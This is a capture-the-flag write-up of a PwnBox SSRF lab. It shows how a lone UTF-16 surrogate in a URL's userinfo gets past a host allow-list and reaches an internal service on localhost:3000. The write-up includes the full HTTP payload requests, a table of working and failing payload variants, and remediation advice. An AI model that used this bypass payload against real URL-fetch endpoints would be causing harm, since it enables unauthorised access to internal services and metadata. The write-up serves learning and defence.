---
title: "Riddler: SSRF allow-list bypass via Unicode surrogate question-mark conversion"
date: 2026-12-30
source: "https://pwnbox.io/challenges/riddler"
description: "A PwnBox SSRF lab where a lone UTF-16 surrogate in the URL userinfo was converted to a replacement character and then a question mark, truncating the authority to localhost:3000."
tags: [ssrf, unicode, surrogates, pwnbox, ctf]
---

Riddler was a PwnBox SSRF lab split into four rooms. The goal was to reach a hidden service on `localhost:3000` through a URL-fetch endpoint that only accepted `riddler.pwnbox.io`, and recover the flag.

**Result:** the winning JSON body was `{"url":"http://localhost:3000\udc2a@riddler.pwnbox.io/"}` where `\udc2a` is a literal JSON escape for a lone low surrogate. The validator saw the allowed host `riddler.pwnbox.io` after `@`; a downstream parser turned the unpaired surrogate into the U+FFFD replacement character and simplified it to `?`, so the URL actually fetched had authority `localhost:3000`. The internal HQ response leaked the final room path, which returned `pwnbox{<redacted>}`.

## Room one and room two

`GET /` returned the first room: "Enter the date of a special day as the password", with the hint "(Psst, spoiler: it's your own day, Batty!)". The password was `September19`.

Posting `password=September19` to the room-one route `/riddle-<hash>` redirected to room two, `/torture-<hash>`. The room-two loader fetched `/assets/fx-<hash>.js`. That script exposed two arrays:

```javascript
var C = {
  bank: ["5fc4", "d5b0", "22da", "7c92", "1c7e", "40d2", "b13e", "5405"],
  ns: ["/", "a", "s", "k", "-"]
};
var next = C.ns.join("") + C.bank.join("");
```

The arrays are re-seeded per build, so room two has to be parsed each time. Joining them gave the room-three route `/ask-<hash>`.

## The room three API

Room three's riddle pointed straight at the target:

> If I was `localhost:3000`, you had to request me? But you know? You can't reach me baby?

The page contained a form that posted JSON `{"url":"..."}` to `/ask-<hash>/api/v1/where_is_riddler`. The API required the session cookie plus `Origin` and `Referer` headers, and returned:

- `asked` — the host the request resolved to;
- `status` — the status of the fetched response;
- `body` — the fetched body;
- `error` — why the URL was rejected.

The normal request was accepted:

```http
POST /ask-<hash>/api/v1/where_is_riddler HTTP/1.1
Host: riddler-<instance>.pwnbox-lab.com
Content-Type: application/json
Origin: https://riddler-<instance>.pwnbox-lab.com
Referer: https://riddler-<instance>.pwnbox-lab.com/ask-<hash>

{"url":"http://riddler.pwnbox.io/"}
```

It returned the 250-byte front-desk decoy:

```text
    THE RIDDLER -- FRONT DESK
    -------------------------

    Nobody is home, Batman.

    Did you really think I would publish my address? I am somewhere
    much closer to you than this. Somewhere you cannot reach.

    Ask again. Ask better. ?
```

Requesting the internal host directly was blocked with `{"ok":false,"asked":"localhost","error":"I only ever answer at riddler.pwnbox.io. You asked someone else."}`. The page's JavaScript also noted that the first response lines show "which host the allow-list saw, and which one the fetcher dialled" — so the task was to make those two disagree.

## The surrogate → replacement character → `?` chain

An allow-list URL bypass needs one parser to see the allowed host and the fetcher to see the internal host. Earlier attempts focused on normal URL-parser differentials (userinfo, backslash, percent/HTML/Unicode encodings, multi-`@`, decoder chains), but validation and fetching agreed on the host for all of those.

A less common parser differential lives in UTF-16 surrogates. Surrogates are only valid as a low+high pair (as used by emoji). An unpaired surrogate in a string is invalid UTF-16; some parsers replace it with the U+FFFD replacement character, and some downstream parsers simplify U+FFFD to a plain `?`. In a URL, `?` terminates the authority and starts the query string.

That gave the payload shape `http://localhost:3000<X>@riddler.pwnbox.io/` with the lone surrogate as `<X>`. The JSON had to contain the literal escape `\udc2a` so the JSON parser produced a lone surrogate in the JavaScript string — not an actual U+FFFD character:

```http
POST /ask-<hash>/api/v1/where_is_riddler HTTP/1.1
Host: riddler-<instance>.pwnbox-lab.com
Content-Type: application/json
Origin: https://riddler-<instance>.pwnbox-lab.com
Referer: https://riddler-<instance>.pwnbox-lab.com/ask-<hash>

{"url":"http://localhost:3000\udc2a@riddler.pwnbox.io/"}
```

The API returned `ok: true`, `asked: "localhost:3000"`, `status: 200`, and the internal service body instead of the front desk:

```text
    ?  R I D D L E R   H Q  ?        127.0.0.1:3000
    ----------------------------------------------------

    Well, well, well.

    Nobody has ever knocked on this door, Batman. It is not on a map,
    it is not in a list, and it does not answer to anything outside
    this machine. And yet here you are.

    A question mark got you in.
    Of course it did. I AM the question mark.

    Your last room:

        /answer-<hash>
```

The controls pinned down the boundary:

| Payload modifier | Result |
| --- | --- |
| `\udc2a` (lone low surrogate) | `200`, `asked: "localhost:3000"`, internal HQ body |
| `\ud83d` (lone high surrogate) | `200`, `asked: "localhost:3000"`, internal HQ body |
| `\udc2a\udc2a` (repeated lone low surrogate) | `200`, `asked: "localhost:3000"`, internal HQ body |
| `\ufffd` (explicit U+FFFD) | front-desk decoy, `asked: "riddler.pwnbox.io:80"` |
| `%EF%BF%BD` (percent-encoded U+FFFD) | front-desk decoy, `asked: "riddler.pwnbox.io:80"` |
| `http://localhost:3000/riddler.pwnbox.io/` | `400`, `asked: "localhost"`, host error |

Why only the lone surrogate worked: the explicit replacement character is already an ordinary character and does not go through the unpaired-surrogate conversion. The unpaired surrogate is accepted by validation, then gets replaced and simplified to `?` on the way to the fetcher.

## Final room and flag

Fetching the disclosed `/answer-<hash>` path in the solved session returned the final "Solved" page with the flag `pwnbox{<redacted>}`. The flavour text gave the Riddler's coordinates (`33°51′25.8″S 151°12′54.3″E`) and date (September 19th, 2026).

## Impact

The public URL-fetch endpoint reached an internal-only service on loopback (`127.0.0.1:3000`) despite a host allow-list for `riddler.pwnbox.io`, returned the internal response body, and exposed the path to the final room. In a real application this is a full SSRF: internal services, admin interfaces, and cloud metadata endpoints can be requested with the application's network position.

## Root cause

The allow-list validation and the fetch processing stage parsed the URL differently. The validator saw the allowed host `riddler.pwnbox.io` after `@` and accepted the unpaired UTF-16 surrogate in the userinfo. A downstream parser/processor converted the lone surrogate to U+FFFD and simplified it to `?`, which terminated the authority at `localhost:3000`; the fetcher then connected to `127.0.0.1:3000` with `@riddler.pwnbox.io/` left in the query/path. The API also returned the raw internal response body to the client.

## Remediation

- Reject unpaired UTF-16 surrogates and ill-formed UTF-8 during JSON and URL parsing; fail closed instead of substituting replacement characters.
- Parse the URL once with a single standards-compliant parser, validate the exact parsed hostname and port, and fetch the same serialized URL. Avoid a second parser or decoder in the fetch path.
- Reject userinfo (`@`) and control characters in host inputs. Resolve the hostname and block loopback, private, link-local, and metadata addresses after validation; pin the validated IP and revalidate redirects.
- Do not return raw internal response bodies in API responses.

## Conclusion

The Riddler's question-mark theme was the clue: a lone UTF-16 surrogate in the userinfo made the validator see `riddler.pwnbox.io` while the fetcher resolved the authority to `localhost:3000`. That turned the room-three URL check into an internal HQ disclosure and led to the final flag.

```text
Room 1: password September19
  └─ Room 2: fx-*.js → ns.join("") + bank.join("") = /ask-<hash>
        └─ POST /api/v1/where_is_riddler
              {"url":"http://localhost:3000\udc2a@riddler.pwnbox.io/"}
                ├─ validator parser: sees @riddler.pwnbox.io → allowed host
                └─ downstream processor: lone surrogate → U+FFFD → ?
                      └─ authority ends at localhost:3000 → fetch 127.0.0.1:3000
                            └─ HQ body leaks /answer-<hash>
                                  └─ GET /answer-<hash> → pwnbox{<redacted>}
```
